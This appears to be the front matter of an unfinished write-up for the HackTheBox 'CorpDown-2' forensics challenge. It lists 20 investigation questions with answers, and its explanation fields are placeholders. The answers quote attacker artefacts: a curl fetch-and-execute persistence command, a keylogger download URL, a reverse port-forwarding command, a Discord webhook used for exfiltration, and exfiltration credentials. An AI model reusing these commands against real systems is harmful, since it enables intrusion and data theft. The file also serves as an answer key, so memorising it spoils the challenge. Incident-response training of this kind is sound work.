---
layout: writeup
title: "CorpDown-2 — HTB Sherlock Writeup"
name: "CorpDown-2"
category: "DFIR"
difficulty: "Hard"
platform: "HTB"
os: "Windows"
reading_time: 10
date: "2026-07-11 14:48:15 -04:00"
image: "/assets/images/writeups/corpdown2/corpdown2.png"
description: "An in-depth investigation of the CorpDown-2 sherlock from HackTheBox (HTB)"

#stuff
summary: |
         A security breach was detected on TriDsk-WKS01 shortly after an employee returned from vacation. The TriDsk corporate IR team identified additional anomalous activity but prematurely initiated containment and eradication before completing identification, analysis, and scoping, limiting situational awareness. The threat actor observed IR interference and adapted their operations, accelerating lateral movement across the corporate network and leveraging existing persistence. This facilitated backup deletion and large-scale data exfiltration, culminating in a Corp Down scenario that rendered standard restoration procedures ineffective.

#stuff
overview_title: "Blind Analysis"
overview:
  - |
    Text
  - |
    Text
  - |
    Text

#stuff
side_notes:
  - |
    Text
  - |
    Text
  - |
    Text

#stuff
cards:
  card1:
    card_title: "question 01"
    question: "The threat actor abused an internal communication service between employees and shared a malicious file to facilitate lateral movement within the network. this activity is believed to have originated from tridsk-wks02 which was recently compromised. provide the full path of the file that was downloaded."
    answer: "C:\\Users\\Martha\\Downloads\\TriDsk-OCT-2025_ReleaseNotes_v1.pdf.lnk"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card2:
    card_title: "question 02"
    question: "The threat actor downloaded a keylogger to the endpoint to capture user keystrokes. provide the exact url used to download the keylogger."
    answer: "http://93.121.68.219:8908/645.exe"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card3:
    card_title: "question 03"
    question: "The threat actor identified and abused a protocol that enabled pivoting to other endpoint within the environment. they used a tool to facilitate further lateral movement abusing this protocol. find the full command line used to move laterally using port forwarding."
    answer: "powershell -Command C:\\Users\\martha\\AppData\\Local\\Temp\\svchosts.exe client --fingerprint YyOMHvo9v7CraOiZmWDmEuRvP6fiIsIeroYRZUqq7f0= 93.121.68.219:8080 R:8000:10.101.1.12:22"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card4:
    card_title: "question 04"
    question: "To force the user to re-enter their credentials for credential harvesting, the threat actor deployed a script that continuously monitors for the execution of the process related to the protocol being abused and immediately terminates it. provide the process termination time."
    answer: "2025-12-26 00:52:51"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card5:
    card_title: "question 05"
    question: "Identify the time interval (in milliseconds) that the keylogger waits before sending captured data to the server."
    answer: "1200000"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card6:
    card_title: "question 06"
    question: "The keylogger exfiltrated captured data to a remote server. provide the full destination url."
    answer: "https://discord.com/api/webhooks/1452445434894221455/pKIO5TZGrGL7KaWLb_H03S61nI9OcRe_UKvEHhOBgG507IyprUxzYzBSOyTj46c2AVCY"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card7:
    card_title: "question 07"
    question: "After harvesting credentials, the threat actor moved laterally to another endpoint. when did they successfully authenticate to the new endpoint?"
    answer: "2025-12-26 01:33:03"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card8:
    card_title: "question 08"
    question: "After moving laterally to the second system, the threat actor downloaded two malicious executables. when was the second executable file downloaded?"
    answer: "2025-12-26 01:50:20"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card9:
    card_title: "question 09"
    question: "The threat actor established persistence on this newly compromised endpoint after successfully escalating privileges. what is the full command that is executed as part of the persistence mechanism?"
    answer: "curl -fsSL http://93.121.68.219:8908/updat3 -o /dev/shm/.upd&& chmod +x /dev/shm/.upd&& /dev/shm/.upd"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card10:
    card_title: "question 10"
    question: "Determine the total dwell time, in minutes, that the threat actor spent on the second endpoint."
    answer: "230.42"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card11:
    card_title: "question 11"
    question: "The threat actor performed lateral movement from second compromised endpoint to another endpoint. which alternative user account was used to access the target endpoint?"
    answer: "FileSrv_Admin"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card12:
    card_title: "question 12"
    question: "The threat actor obtained initial access on third machine by downloading and executing a malicious executable. provide the full command used to execute the malicious file."
    answer: "powershell -c Start-Process C:\\Users\\Administrator\\Music\\update.exe"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card13:
    card_title: "question 13"
    question: "What is the full file path associated with the malicious service created on the third compromised endpoint?"
    answer: "\\\\127.0.0.1\\ADMIN$\\f94c290.exe"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card14:
    card_title: "question 14"
    question: "When was windows defender real-time protection disabled on the endpoint?"
    answer: "2025-12-26 02:48:44"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card15:
    card_title: "question 15"
    question: "The threat actor created a new user account and added it to the 'domain admins' group. what is the name of the user account?"
    answer: "s1rx"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card16:
    card_title: "question 16"
    question: "The threat actor attempted to enable the rdp protocol on the endpoint but failed in doing so. they then moved laterally to another endpoint and successfully enabled rdp for remote access. when was rdp enabled?"
    answer: "2025-12-26 04:14:10"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card17:
    card_title: "question 17"
    question: "After enabling rdp on the fourth endpoint, when did the attacker successfully log in via rdp using the backdoor account?"
    answer: "2025-12-26 04:23:02"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card18:
    card_title: "question 18"
    question: "The threat actor identified an application used by the it team, installed it using the installer file already on the system and abused it for data exfiltration. what is the application name and version?"
    answer: "WinSCP 6.5.3"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card19:
    card_title: "question 19"
    question: "What was the full file path of the staged data that the threat actor later exfiltrated?"
    answer: "C:\\Users\\Public\\Downloads\\Backup.7z"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card20:
    card_title: "question 20"
    question: "What username and password did the threat actor use to authenticate to the external exfiltration server?"
    answer: "s1rx:S1rx_vzNDP79yv"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

#stuff
notes:
  - |
    Text
  - |
    Text
  - |
    Text

#stuff
configure:
  prompt: ">"

#<img src="/assets/images/writeups/corpdown2/brutus.png loading="lazy">
---
{% include writeup-data.html %}